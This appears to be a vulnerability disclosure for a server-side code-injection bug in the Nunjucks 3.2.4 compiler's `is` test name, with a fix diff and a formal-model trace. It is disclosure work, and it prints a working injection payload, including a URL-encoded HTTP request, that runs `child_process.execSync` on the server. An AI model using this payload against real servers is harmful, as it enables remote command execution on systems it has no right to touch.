# Nunjucks 3.2.4 emits the `is` test name into generated JavaScript without escaping, allowing server-side code injection

`nunjucks@3.2.4` is the latest npm release, published in 2023. Its compiler parses the right side of an `is` test expression and emits the decoded test name directly into the generated JavaScript string `env.getTest("<name>")`. Quotes, backslashes or JavaScript expressions in the test name are not escaped again, so a value such as `defined"),process.getBuiltinModule("child_process").execSync("id"),env.getTest("defined` breaks out of the string and runs in the server process when the template renders.

## The bug

The installed `nunjucks@3.2.4` compiler at `nunjucks/src/compiler.js:288-302` takes `right` from the parsed `is` operand and concatenates it into a JavaScript double-quoted string literal:

```js
var right = node.right.name
  ? node.right.name.value
  : // otherwise go with the symbol value
    node.right.value;
this._emit('env.getTest("' + right + '").call(context, ');
```

The parser accepts a string literal on the right side of `is`, and the template lexer decodes escapes from that literal. A normal application pattern embeds a request value with `JSON.stringify(testName)` inside generated template source:

```js
const source = "{{ 1 is " + JSON.stringify(testName) + " }}";
env.renderString(source, {});
```

`JSON.stringify` quotes the value safely for the template syntax, but `compileIs` emits the decoded value raw into generated JavaScript. The payload closes the `"` and `)` of `env.getTest("...")`, adds a comma expression that executes `child_process.execSync`, and reopens `env.getTest("` so the rest of the generated call remains syntactically valid.

A fresh `nunjucks@3.2.4` and `express@5.3.0` install was served on non-loopback `172.31.2.11:33224`. An unauthenticated `GET /render?name=...` returned HTTP 200 and executed `id` in the Node server process, writing the proof file:

```console
$ NUNJUCKS_NODE_MODULES=…/node_modules node audit/repro/nunjucks-compile-is-code-injection.mjs
nunjucks=3.2.4 express listening=http://172.31.2.11:33224
request=GET /render?name=defined%22)%2Cprocess.getBuiltinModule(%22child_process%22).execSync(%22id%20%3E%20%2Ftmp%2Fnunjucks-compile-is-repro-LYKvLw%2Frce-proof.txt%22)%2Cenv.getTest(%22defined
status=200
body="function defined(value) {\n  return value !== undefined;\n}"
markerExists=true
markerContent="uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd),987(docker)\n"
```

OSV returns `{}` for `nunjucks@3.2.4`; the package-wide OSV records are the older skip-to-XSS issues `GHSA-f7ph-p5rv-phw2` and `GHSA-x77j-w7wf-fjmw`, fixed long before 3.2.4. Upstream `master` `nunjucks/src/compiler.js:354-361` still emits `this._emit('env.getTest("' + right + '").call(context, ');` with no escaping, so the current release remains vulnerable.

Nunjucks documentation warns that it does not sandbox untrusted template definitions, and arbitrary template source can already reach JavaScript reflection. The new issue is distinct from that documented caveat: it is a compiler escaping bug in the `is` test operand that lets a single quoted value become executable JavaScript even when the surrounding template is treated as trusted or generated with `JSON.stringify`. CVSS 3.1 is **8.8** (`AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) when a low-privileged or template-authoring user influences the test name. If the interpolated value is fed from an unauthenticated HTTP parameter as in the repro, the honest score is **9.8** (`PR:N`).

## The model

A user value quoted as a template string must remain data when the compiler emits the test lookup. The invariant: generated code can only execute an injected payload after the compiler escapes the test name.

```ts
let serverStarted = false;
let valueQuotedWithJsonStringify = false;
let compilerEscapedTestName = false;
let payloadExecuted = false;

export function startServer(): void {
  if (serverStarted) return;
  serverStarted = true;
}

export function embedUserValue(): void {
  if (!serverStarted || valueQuotedWithJsonStringify) return;
  valueQuotedWithJsonStringify = true;
}

export function compileIsTestName(): void {
  if (!valueQuotedWithJsonStringify || compilerEscapedTestName) return;
  payloadExecuted = true;
}

export function quotedValueCannotExecute(): boolean {
  return !payloadExecuted || compilerEscapedTestName;
}
```

## What TLA-ts found

```text
Error: Invariant quotedValueCannotExecute is violated.

State 1: <Initial predicate>
/\ serverStarted = FALSE
/\ valueQuotedWithJsonStringify = FALSE
/\ compilerEscapedTestName = FALSE
/\ payloadExecuted = FALSE

State 2: <startServer()>
/\ serverStarted = TRUE
/\ valueQuotedWithJsonStringify = FALSE
/\ compilerEscapedTestName = FALSE
/\ payloadExecuted = FALSE

State 3: <embedUserValue()>
/\ serverStarted = TRUE
/\ valueQuotedWithJsonStringify = TRUE
/\ compilerEscapedTestName = FALSE
/\ payloadExecuted = FALSE

State 4: <compileIsTestName()>
/\ serverStarted = TRUE
/\ valueQuotedWithJsonStringify = TRUE
/\ compilerEscapedTestName = FALSE
/\ payloadExecuted = TRUE
```

## The fix

Serialize the test name as a JavaScript string instead of concatenating it into the generated source:

```diff
--- a/nunjucks/src/compiler.js
+++ b/nunjucks/src/compiler.js
@@ -291,7 +291,7 @@
     var right = node.right.name ? node.right.name.value
     // otherwise go with the symbol value
     : node.right.value;
-    this._emit('env.getTest("' + right + '").call(context, ');
+    this._emit('env.getTest(' + JSON.stringify(String(right)) + ').call(context, ');
     this.compile(node.left, frame);
     // compile the arguments for the callable if they exist
     if (node.right.args) {
```
